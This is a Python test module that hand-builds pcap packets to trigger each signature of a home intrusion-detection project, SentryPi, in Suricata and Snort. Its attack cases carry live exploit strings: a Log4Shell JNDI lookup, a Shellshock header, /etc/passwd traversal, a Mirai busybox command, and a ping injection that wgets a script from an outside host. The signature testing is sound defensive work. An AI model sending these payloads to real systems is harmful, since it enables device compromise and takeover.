"""Packet captures of the attacks SentryPi's signatures detect, shared by the engine tests.

Each entry of ``RULE_CASES`` is built to trigger exactly one SentryPi signature (same
SIDs in the Suricata and Snort rule files). ``tests/integration/test_suricata_real.py``
and ``test_snort_real.py`` run the real engines on them, and the recording scripts use
them to capture real alerts for the simulated feed.
"""

from __future__ import annotations

import struct
from pathlib import Path

PKT_TIME = 1_765_828_801  # 2025-12-15T20:00:01Z


# --------------------------------------------------------------------------- pcap writer
def _checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\0"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def _ip(src: str, dst: str, proto: int, payload: bytes) -> bytes:
    def addr(a: str) -> bytes:
        return bytes(int(x) for x in a.split("."))

    header = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 1, 0, 64, proto, 0, addr(src), addr(dst))
    header = header[:10] + struct.pack("!H", _checksum(header)) + header[12:]
    return header + payload


def _l4_checksum(src: str, dst: str, proto: int, segment: bytes) -> int:
    pseudo = bytes(int(x) for x in src.split(".")) + bytes(int(x) for x in dst.split("."))
    pseudo += struct.pack("!BBH", 0, proto, len(segment))
    return _checksum(pseudo + segment)


def tcp_syn(src: str, sport: int, dst: str, dport: int) -> bytes:
    seg = struct.pack("!HHIIBBHHH", sport, dport, 1000, 0, 5 << 4, 0x02, 64240, 0, 0)
    seg = seg[:16] + struct.pack("!H", _l4_checksum(src, dst, 6, seg)) + seg[18:]
    return _ip(src, dst, 6, seg)


def udp_dns_query(src: str, sport: int, dst: str, name: str) -> bytes:
    qname = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0"
    dns = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + qname + struct.pack("!HH", 1, 1)
    seg = struct.pack("!HHHH", sport, 53, 8 + len(dns), 0) + dns
    seg = seg[:6] + struct.pack("!H", _l4_checksum(src, dst, 17, seg)) + seg[8:]
    return _ip(src, dst, 17, seg)


def tcp(src: str, sport: int, dst: str, dport: int, flags: int, seq: int = 1000, ack: int = 0,
        payload: bytes = b"") -> bytes:
    seg = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 5 << 4, flags, 64240, 0, 0) + payload
    seg = seg[:16] + struct.pack("!H", _l4_checksum(src, dst, 6, seg)) + seg[18:]
    return _ip(src, dst, 6, seg)


SYN, ACK, PSH, FIN, URG = 0x02, 0x10, 0x08, 0x01, 0x20


def tcp_session(client: str, cport: int, server: str, sport: int, payload: bytes) -> list[bytes]:
    """A three-way handshake and one data segment, so ``flow:established`` rules see it."""
    return [
        tcp(client, cport, server, sport, SYN, seq=1000),
        tcp(server, sport, client, cport, SYN | ACK, seq=5000, ack=1001),
        tcp(client, cport, server, sport, ACK, seq=1001, ack=5001),
        tcp(client, cport, server, sport, PSH | ACK, seq=1001, ack=5001, payload=payload),
    ]


def udp(src: str, sport: int, dst: str, dport: int, payload: bytes) -> bytes:
    seg = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload
    seg = seg[:6] + struct.pack("!H", _l4_checksum(src, dst, 17, seg)) + seg[8:]
    return _ip(src, dst, 17, seg)


def icmp_echo(src: str, dst: str, size: int, seq: int = 1) -> bytes:
    msg = struct.pack("!BBHHH", 8, 0, 0, 0x4242, seq) + b"A" * size
    msg = msg[:2] + struct.pack("!H", _checksum(msg)) + msg[4:]
    return _ip(src, dst, 1, msg)


def write_pcap(path: Path, packets: list[bytes], step: float = 1.0) -> None:
    """Packets ``step`` seconds apart; floods use a small step to fit a rule's time window."""
    eth = bytes.fromhex("020000000001" "020000000002" "0800")
    with path.open("wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i, pkt in enumerate(packets):
            frame = eth + pkt
            usec = 250_000 + round(i * step * 1_000_000)
            fh.write(struct.pack("<IIII", PKT_TIME + usec // 1_000_000, usec % 1_000_000, len(frame), len(frame)))
            fh.write(frame)


# --------------------------------------------------------------------------- attack cases
HOME, HOME2, OUT = "192.168.1.20", "192.168.1.30", "198.51.100.7"


def _http(path: str, headers: str = "") -> bytes:
    return f"GET {path} HTTP/1.1\r\nHost: cam\r\n{headers}\r\n".encode()


# sid -> (packets, step between packets). Each is built to trigger exactly that rule.
RULE_CASES: dict[int, tuple[list[bytes], float]] = {
    1000001: ([tcp(HOME, 50001, OUT, 23, SYN)], 1.0),
    1000002: ([tcp(OUT, 50001, HOME, 2323, SYN)], 1.0),
    1000003: ([udp_dns_query(HOME, 40000, "192.168.1.1", "abcdefghijklmnop.onion")], 1.0),
    1000004: (tcp_session(OUT, 50002, HOME, 80, _http("/shell?cmd=cd+/tmp+%26%26+/bin/busybox+MIRAI")), 0.01),
    1000005: ([tcp(HOME, 50003, OUT, 4444, SYN)], 1.0),
    1000006: ([tcp(HOME, 50004, OUT, 9001, SYN)], 1.0),
    1000007: ([icmp_echo(HOME, OUT, 1000, seq=i) for i in range(6)], 0.5),
    1000008: (tcp_session(HOME, 50005, OUT, 3333,
                          b'{"id":1,"method":"mining.subscribe","params":["xmrig/6.21"]}\n'), 0.01),
    1000010: ([tcp(OUT, 40000 + i, HOME, 1000 + i, 0) for i in range(6)], 0.01),
    1000011: ([tcp(OUT, 40000 + i, HOME, 1000 + i, FIN | PSH | URG) for i in range(6)], 0.01),
    1000012: ([tcp(OUT, 40000 + i, HOME, 1000 + i, SYN) for i in range(26)], 0.01),
    1000013: ([tcp(HOME, 40000 + i, HOME2, 1000 + i, SYN) for i in range(41)], 0.01),
    1000020: ([tcp(OUT, 40000 + i, HOME, 22, SYN) for i in range(11)], 0.5),
    1000021: ([tcp(HOME, 40000 + i, OUT, 22, SYN) for i in range(21)], 0.5),
    1000022: (tcp_session(OUT, 50006, HOME, 80, _http("/", "Authorization: Basic YWRtaW46YWRtaW4=\r\n")), 0.01),
    1000023: ([tcp(OUT, 50007, HOME, 3389, SYN)], 1.0),
    1000030: (tcp_session(OUT, 50008, HOME, 8080, _http("/?q=${jndi:ldap://198.51.100.7/a}")), 0.01),
    1000031: (tcp_session(OUT, 50009, HOME, 80, _http("/cgi-bin/status", "User-Agent: () { :; }; /bin/id\r\n")), 0.01),
    1000032: (tcp_session(OUT, 50010, HOME, 80, _http("/cgi-bin/../../../../etc/passwd")), 0.01),
    1000033: (tcp_session(OUT, 50011, HOME, 80, _http("/ping.cgi?ip=1.1.1.1;wget http://198.51.100.7/x.sh")), 0.01),
    1000040: ([tcp(HOME, 50012, OUT, 445, SYN)], 1.0),
    1000041: ([udp(OUT, 50013, HOME, 1900, b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n\r\n")], 1.0),
    1000042: (tcp_session(HOME, 50014, OUT, 21, b"PASS hunter2\r\n"), 0.01),
}




def normal_home_traffic() -> list[bytes]:
    """Ordinary traffic that must fire no SentryPi signature."""
    return [
        *tcp_session(HOME, 50100, "93.184.216.34", 443, b"\x16\x03\x01\x00\x05hello"),
        *tcp_session(HOME, 50101, "93.184.216.34", 80, _http("/index.html")),
        *tcp_session(HOME2, 50102, HOME, 8080, _http("/api/status", "Authorization: Basic dXNlcjpzM2NyZXQ=\r\n")),
        udp_dns_query(HOME, 40001, "192.168.1.1", "time.example.com"),
        udp(HOME, 50103, "239.255.255.250", 1900, b"M-SEARCH * HTTP/1.1\r\n\r\n"),
        icmp_echo(HOME, "93.184.216.34", 56),
        *[tcp(HOME, 41000 + i, "93.184.216.34", 443, SYN) for i in range(10)],
    ]
